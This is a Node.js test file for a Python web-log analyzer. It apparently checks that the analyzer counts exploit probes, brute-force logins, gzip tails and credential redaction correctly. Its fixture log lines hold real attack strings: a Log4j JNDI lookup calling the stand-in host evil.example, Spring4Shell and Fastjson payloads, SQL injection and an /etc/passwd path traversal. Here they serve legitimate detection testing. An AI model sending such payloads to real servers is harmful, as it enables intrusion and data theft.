import test from 'node:test'
import assert from 'node:assert/strict'
import fs from 'node:fs/promises'
import os from 'node:os'
import path from 'node:path'
import { spawnSync } from 'node:child_process'
import { fileURLToPath } from 'node:url'

const HERE = path.dirname(fileURLToPath(import.meta.url))
const SCRIPT = path.join(HERE, '..', 'scripts', 'web_logs.py')
const MONTHS = ['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec']

function apacheTime(date) {
  const iso = date.toISOString() // 2026-12-25T12:00:00.000Z
  const [ymd, hms] = iso.slice(0, 19).split('T')
  const [year, month, day] = ymd.split('-').map(Number)
  return `${String(day).padStart(2, '0')}/${MONTHS[month - 1]}/${year}:${hms} +0000`
}

test('web log analyzer detects Java/Web exploit probes and auth brute force in a fixture', async (t) => {
  const probe = spawnSync('python3', ['--version'], { encoding: 'utf8' })
  if (probe.error || probe.status !== 0) {
    t.skip('python3 is not available for the fixture test')
    return
  }
  const tmp = await fs.mkdtemp(path.join(os.tmpdir(), 'sc-web-logs-'))
  try {
    const now = Date.now()
    const recent = apacheTime(new Date(now - 3600 * 1000))
    const old = apacheTime(new Date(now - 8 * 86400 * 1000))
    const line = (time, ip, request, status) =>
      `${ip} - - [${time}] "${request}" ${status} 128 "-" "fixture-agent"`
    const lines = [
      line(recent, '203.0.113.10', 'GET /search?q=%24%7Bjndi%3Aldap%3A%2F%2Fevil.example%2Fa%7D HTTP/1.1', 404),
      line(recent, '203.0.113.11', 'GET /app?class.module.classLoader.resources.context.parent.pipeline.first.pattern=x HTTP/1.1', 400),
      line(recent, '203.0.113.12', 'GET /api/fastjson?payload=%7B%22%40type%22%3A%22com.sun.rowset.JdbcRowSetImpl%22%7D HTTP/1.1', 400),
      line(recent, '203.0.113.13', 'GET /products?q=1%20UNION%20SELECT%20password%20FROM%20users HTTP/1.1', 404),
      line(recent, '203.0.113.14', 'GET /download?file=../../../../etc/passwd HTTP/1.1', 403),
      line(recent, '203.0.113.15', 'GET /actuator/env HTTP/1.1', 404),
      line(recent, '203.0.113.16', 'GET /wls-wsat/CoordinatorPortType HTTP/1.1', 404),
      line(old, '203.0.113.99', 'GET /old?x=%24%7Bjndi%3Aldap%3A%2F%2Fevil.example%2Fa%7D HTTP/1.1', 404),
    ]
    for (let i = 0; i < 25; i += 1) lines.push(line(recent, '203.0.113.50', 'POST /api/mobile/v1/auth/login HTTP/1.1', 401))
    lines.push(line(recent, '203.0.113.50', 'POST /api/mobile/v1/auth/login HTTP/1.1', 200))
    const logPath = path.join(tmp, 'access.log')
    await fs.writeFile(logPath, lines.join('\n') + '\n')
    const py = [
      'import importlib.util, sys, time',
      `spec = importlib.util.spec_from_file_location("wl", ${JSON.stringify(SCRIPT)})`,
      'm = importlib.util.module_from_spec(spec); spec.loader.exec_module(m)',
      'm.build_report([sys.argv[1]], time.time())',
    ].join('\n')
    const result = spawnSync('python3', ['-c', py, logPath], { encoding: 'utf8', timeout: 15000 })
    assert.equal(result.status, 0, result.stderr)
    const report = JSON.parse(result.stdout)
    assert.equal(report.source, 'web-logs')
    assert.equal(report.scannedFiles, 1)
    assert.equal(report.patterns.log4j_jndi.count, 1, 'events older than the 7-day window must be ignored')
    assert.equal(report.patterns.spring_spel_rce.count, 1)
    assert.equal(report.patterns.fastjson_deser.count, 1)
    assert.equal(report.patterns.sqli_probe.count, 1)
    assert.equal(report.patterns.path_traversal_probe.count, 1)
    assert.equal(report.patterns.sensitive_java_endpoint.count, 1)
    assert.equal(report.patterns.weblogic_rce.count, 1)
    assert.ok(report.patterns.log4j_jndi.topIps.some((row) => row.ip === '203.0.113.10' && row.count === 1))
    assert.ok(report.patterns.log4j_jndi.paths[0].length < 160)
    const auth = report.authFailures.byIp.find((row) => row.ip === '203.0.113.50')
    assert.equal(auth.failCount, 25)
    assert.equal(auth.successCount, 1)
    assert.equal(report.authFailures.total, 25)
    assert.ok(!result.stdout.includes('evil.example/a%7D'), 'raw query strings should not be echoed')
  } finally {
    await fs.rm(tmp, { recursive: true, force: true })
  }
})

test('web log analyzer handles ISO timestamps, newest gzip tail and credential redaction', async (t) => {
  const probe = spawnSync('python3', ['--version'], { encoding: 'utf8' })
  if (probe.error || probe.status !== 0) {
    t.skip('python3 is not available for the fixture test')
    return
  }
  const tmp = await fs.mkdtemp(path.join(os.tmpdir(), 'sc-web-audit-'))
  try {
    const now = Date.now()
    const iso = new Date(now - 1800 * 1000).toISOString().replace('Z', '+08:00')
    const logPath = path.join(tmp, 'access.log')
    await fs.writeFile(logPath, [
      `203.0.113.10 - - [${iso}] "GET /actuator/env HTTP/1.1" 404 10 "-" "fixture"`,
      'ERROR Hibernate: password=SuperSecret123 class.module.classLoader leaked',
    ].join('\n') + '\n')
    const py = [
      'import importlib.util, sys, time',
      `spec = importlib.util.spec_from_file_location("wl", ${JSON.stringify(SCRIPT)})`,
      'm = importlib.util.module_from_spec(spec); spec.loader.exec_module(m)',
      'm.build_report([sys.argv[1]], time.time())',
    ].join('\n')
    const result = spawnSync('python3', ['-c', py, logPath], { encoding: 'utf8', timeout: 15000 })
    assert.equal(result.status, 0, result.stderr)
    const report = JSON.parse(result.stdout)
    assert.equal(report.patterns.sensitive_java_endpoint.count, 1, 'ISO timestamp with offset must not crash')
    const spel = report.patterns.spring_spel_rce
    assert.equal(spel.count, 1)
    assert.ok(!result.stdout.includes('SuperSecret123'), 'credentials must be redacted from evidence')
    assert.equal(spel.paths.length, 0, 'raw application log lines must not be used as sample paths')

    // gzip: newest signature at the very end must be found
    const gz = spawnSync('python3', ['-c', [
      'import gzip, sys',
      'with gzip.open(sys.argv[1], "wt") as f:',
      '    for i in range(30000): f.write(f"203.0.113.10 - - [25/Dec/2026:10:00:00 +0000] \\"GET /ok/{i} HTTP/1.1\\" 200 1\\n")',
      '    f.write("203.0.113.11 - - [25/Dec/2026:10:00:00 +0000] \\"GET /actuator/env HTTP/1.1\\" 404 1\\n")',
    ].join('\n'), path.join(tmp, 'access.log.1.gz')], { encoding: 'utf8', timeout: 20000 })
    assert.equal(gz.status, 0, gz.stderr)
    const gzResult = spawnSync('python3', ['-c', py, path.join(tmp, 'access.log.1.gz')], { encoding: 'utf8', timeout: 20000 })
    assert.equal(gzResult.status, 0, gzResult.stderr)
    const gzReport = JSON.parse(gzResult.stdout)
    assert.equal(gzReport.patterns.sensitive_java_endpoint.count, 1, 'newest gzip log lines must be read')

    // plain large file: newest signature at the very end must be found
    const big = path.join(tmp, 'big.log')
    const bigGen = spawnSync('python3', ['-c', [
      'import sys',
      'with open(sys.argv[1], "w") as f:',
      '    for i in range(70000): f.write(f"203.0.113.10 - - [25/Dec/2026:10:00:00 +0000] \\"GET /ok/{i} HTTP/1.1\\" 200 1\\n")',
      '    f.write("203.0.113.11 - - [25/Dec/2026:10:00:00 +0000] \\"GET /actuator/env HTTP/1.1\\" 404 1\\n")',
    ].join('\n'), big], { encoding: 'utf8', timeout: 20000 })
    assert.equal(bigGen.status, 0, bigGen.stderr)
    const bigResult = spawnSync('python3', ['-c', py, big], { encoding: 'utf8', timeout: 20000 })
    assert.equal(bigResult.status, 0, bigResult.stderr)
    assert.equal(JSON.parse(bigResult.stdout).patterns.sensitive_java_endpoint.count, 1, 'newest plain tail lines must be read')
  } finally {
    await fs.rm(tmp, { recursive: true, force: true })
  }
})
